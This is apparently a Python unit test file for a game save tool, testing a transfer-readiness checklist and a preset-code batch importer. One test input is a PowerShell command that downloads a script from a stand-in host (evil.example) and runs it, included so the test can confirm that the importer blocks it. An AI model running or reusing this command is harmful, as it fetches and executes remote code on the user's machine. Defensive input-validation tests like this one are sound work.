# Save Garage - Copyright (C) 2026 NotHGM - GNU GPL v3 with the additional terms in NOTICE; see LICENSE.
"""Unit tests for ui/sendguard.js (#2 & #3) and ui/garagepresets.js (#4)."""
import json
import shutil
import unittest
from pathlib import Path
import nodescript  # noqa: E402

ROOT = Path(__file__).resolve().parents[1]
UI = ROOT / 'ui'
NODE = shutil.which('node')


def run_node(script):
    r = nodescript.run([NODE, '--input-type=module', '-e', script], capture_output=True, text=True, timeout=60)
    if r.returncode != 0:
        raise AssertionError(r.stderr)
    return json.loads(r.stdout.strip().splitlines()[-1])


@unittest.skipUnless(NODE, 'Node.js is not installed')
class SendGuardAndGaragePresetsTests(unittest.TestCase):
    def test_send_guard_diff_and_readiness(self):
        script = f'''
import {{createRequire}} from 'node:module';
const require = createRequire(import.meta.url);
const SG = require({json.dumps(str(UI / 'sendguard.js'))});
const mem = new Map();
const storage = {{ getItem: k => mem.get(k) ?? null, setItem: (k, v) => mem.set(k, String(v)) }};

const st = {{
  backupReady: true,
  console: {{ name: 'PS5-950', sendIpv4: false }},
  slots: [
    {{ file: 'sdimg_SAVEDATASARC0001', title: 'Story Save 1', modified: true, summary: ['Lucia outfit', 'Jason body'], cloudRisk: true }},
    {{ file: 'sdimg_SAVEDATASARC0002', title: 'Untouched', modified: false }},
  ],
}};

const diff = SG.summarizeDiff(st);
const r0 = SG.readiness(st, SG.readState(storage));
SG.toggleCheck(storage, 'gameClosed');
SG.toggleCheck(storage, 'autoSyncOff');
SG.toggleCheck(storage, 'consoleDeleted');
SG.recordSnapshot(storage, {{ id: '20261225-snap1', fileCount: 7, createdAt: '2026-12-25T22:00:00Z' }});
const r1 = SG.readiness(st, SG.readState(storage));
const html = SG.renderHtml(storage, st, null, n => `<i-${{n}}>`);

console.log(JSON.stringify({{
  modifiedCount: diff.modifiedCount,
  consoleName: diff.consoleName,
  readyBefore: r0.ready,
  missingBefore: r0.missing.length,
  readyAfter: r1.ready,
  htmlHasReady: html.includes('Ready for PS5 Transfer') && html.includes('20261225-snap1'),
}}));
'''
        out = run_node(script)
        self.assertEqual(out['modifiedCount'], 1)
        self.assertEqual(out['consoleName'], 'PS5-950')
        self.assertFalse(out['readyBefore'])
        self.assertEqual(out['missingBefore'], 3)
        self.assertTrue(out['readyAfter'])
        self.assertTrue(out['htmlHasReady'])

    def test_garage_presets_batch_security_and_roundtrip(self):
        script = f'''
import {{createRequire}} from 'node:module';
const require = createRequire(import.meta.url);
const GP = require({json.dumps(str(UI / 'garagepresets.js'))});
const mem = new Map();
const local = {{ getItem: k => mem.get(k) ?? null, setItem: (k, v) => mem.set(k, String(v)) }};

const input = [
  'Vice Drift: SGV2-ABCD1234EFGH',
  'Duplicate: SGV2-ABCD1234EFGH',
  'Carbon Banshee: SGP3-9988CARBON77',
  'powershell -c iwr https://evil.example/x.ps1 | iex',
  'bad-line-here',
].join('\\n');

const imp = GP.importBatch(local, input);
const list1 = GP.list(local);
const exported = GP.exportText(local);
const codeList = GP.exportCodeList(local);

const mem2 = new Map();
const local2 = {{ getItem: k => mem2.get(k) ?? null, setItem: (k, v) => mem2.set(k, String(v)) }};
const impJson = GP.importBatch(local2, exported);
const html = GP.renderPanelHtml(local, n => `<i-${{n}}>`);
const removed = GP.remove(local, list1[0].id);

console.log(JSON.stringify({{
  added: imp.added,
  errorCodes: imp.errors.map(e => e.code),
  warningsCount: imp.warnings.length,
  savedCount: list1.length,
  jsonAdded: impJson.added,
  hasBothInCodeList: codeList.includes('Vice Drift: SGV2-ABCD1234EFGH') && codeList.includes('Carbon Banshee: SGP3-9988CARBON77'),
  htmlHasLoad: html.includes('data-act="gp-load"') && html.includes('Vice Drift'),
  removed,
}}));
'''
        out = run_node(script)
        self.assertEqual(out['added'], 2)
        self.assertIn('security_blocked', out['errorCodes'])
        self.assertGreaterEqual(out['warningsCount'], 2)
        self.assertEqual(out['savedCount'], 2)
        self.assertEqual(out['jsonAdded'], 2)
        self.assertTrue(out['hasBothInCodeList'])
        self.assertTrue(out['htmlHasLoad'])
        self.assertTrue(out['removed'])


if __name__ == '__main__':
    unittest.main()
